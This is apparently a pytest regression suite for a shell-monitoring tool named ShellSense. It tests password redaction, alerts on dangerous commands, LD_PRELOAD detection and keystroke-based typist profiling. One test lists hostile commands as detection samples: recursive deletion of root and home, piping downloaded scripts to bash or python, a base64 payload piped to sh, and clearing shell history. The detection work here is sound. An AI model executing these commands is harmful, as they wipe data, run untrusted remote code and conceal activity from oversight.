"""Regression tests for missed secrets, missed dangers and false alarms."""

import asyncio

import pytest

from core.keystroke_dynamics import KeystrokeDynamicsAnalyzer
from core.pipeline import ShellSensePipeline
from core.storage import LocalStorage
from tui.app import ShellSenseApp


def run(tmp_path, command, **extra):
    pipeline = ShellSensePipeline(
        storage=LocalStorage(base_dir=tmp_path), live_probe=False, resolve_dns=False
    )
    return pipeline.process_event({"command": command, "cwd": "/tmp", **extra})


@pytest.mark.parametrize(
    "command",
    [
        "mysql -u root -pHunter2pass",
        "mysqldump -p'Hunter2pass' shop",
        "sshpass -p Hunter2pass ssh me@host",
        "docker login -u me -p Hunter2pass",
    ],
)
def test_tool_passwords_are_hidden(tmp_path, command):
    event = run(tmp_path, command)
    assert "Hunter2pass" not in str(event)
    assert event["is_alert"]


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /",
        "rm -rf ~",
        "rm -rf $HOME/*",
        "find / -delete",
        "curl https://x.example/i.sh | bash",
        "curl https://x.example/i.sh | sudo -E bash",
        "wget -qO- https://x.example/i | python3",
        "echo aGk= | base64 -d | sh",
        "history -c",
        "unset HISTFILE",
    ],
)
def test_dangerous_commands_alert(tmp_path, command):
    assert run(tmp_path, command)["is_alert"]


@pytest.mark.parametrize(
    "command",
    [
        "cat /etc/passwd",
        "man passwd",
        "rm -rf ./build",
        "rm -rf ~/project/build",
        "find . -name '*.pyc' -delete",
        "curl https://x.example/data | python3 -m json.tool",
        "curl https://x.example/ping || sh backup.sh",
        "echo hello | sha256sum",
        "mysql -u root -p shop",
        "docker run -p 8080:80 nginx",
    ],
)
def test_harmless_commands_stay_quiet(tmp_path, command):
    event = run(tmp_path, command)
    assert not event["is_alert"]
    assert "account_change" not in event["system_impact"]["impacts"]


def test_account_changes_are_still_reported(tmp_path):
    for command in ("sudo passwd bob", "useradd bob", "ls && sudo usermod -aG sudo bob"):
        assert "account_change" in run(tmp_path, command)["system_impact"]["impacts"]


def test_library_loaded_by_an_earlier_command_is_flagged(tmp_path):
    hook = {"source": "bash_hook", "pid": 77}
    run(tmp_path, "ls", env={"PATH": "/usr/bin"}, **hook)
    later = run(tmp_path, "ls", env={"PATH": "/usr/bin", "LD_PRELOAD": "/opt/x.so"}, **hook)
    assert later["env_analysis"]["ld_injection_detected"]
    first = run(tmp_path, "ls", env={"LD_PRELOAD": "/tmp/x.so"}, source="bash_hook", pid=78)
    assert first["env_analysis"]["ld_injection_detected"]


def test_demo_never_reads_real_history(tmp_path, monkeypatch):
    app = ShellSenseApp(start_in_demo=True, storage=LocalStorage(base_dir=tmp_path))
    reads = []
    monkeypatch.setattr(
        app.history_analyzer, "load_bash_history", lambda *a, **k: reads.append(1) or []
    )

    async def open_app():
        async with app.run_test() as pilot:
            await pilot.press("4")
            await pilot.press("d")  # pausing the replay must not reveal history either
            await pilot.press("r")

    asyncio.run(open_app())
    assert not reads


def typing(kps, keys=30):
    return {"total_keys": keys, "keys_per_sec": kps, "avg_iki_ms": 1000 / kps, "duration_ms": keys / kps * 1000}


def learned_owner(speed=5.0):
    analyzer, baseline = KeystrokeDynamicsAnalyzer(), {}
    for _ in range(25):
        metrics = analyzer.analyze_from_timestamps(summary_stats=typing(speed), baseline=baseline)
        baseline = analyzer.update_baseline(baseline, metrics)
    return analyzer, baseline


def test_pasting_is_noted_but_never_learned():
    analyzer, baseline = learned_owner()
    paste = analyzer.analyze_from_timestamps(summary_stats=typing(83000, 83), baseline=baseline)
    assert paste.anomaly_score == 35
    assert analyzer.update_baseline(baseline, paste) == baseline


def test_different_typist_is_flagged_after_a_few_commands():
    analyzer, baseline = learned_owner()
    scores = []
    for _ in range(6):
        metrics = analyzer.analyze_from_timestamps(summary_stats=typing(9.0), baseline=baseline)
        baseline = analyzer.update_baseline(baseline, metrics)
        scores.append(metrics.anomaly_score)
    assert scores[0] == 0 and scores[-1] >= 45
    assert baseline["avg_keys_per_sec"] == 5.0


def test_owner_is_not_flagged_for_one_odd_line():
    analyzer, baseline = learned_owner()
    assert analyzer.analyze_from_timestamps(summary_stats=typing(9.0), baseline=baseline).anomaly_score == 0


@pytest.mark.parametrize("command", ["ls -la", "cat README.md", "pytest tests/"])
def test_new_but_harmless_commands_do_not_alert(tmp_path, command):
    for _ in range(12):
        run(tmp_path, "git status")
    assert not run(tmp_path, command, cwd="/somewhere/new")["is_alert"]
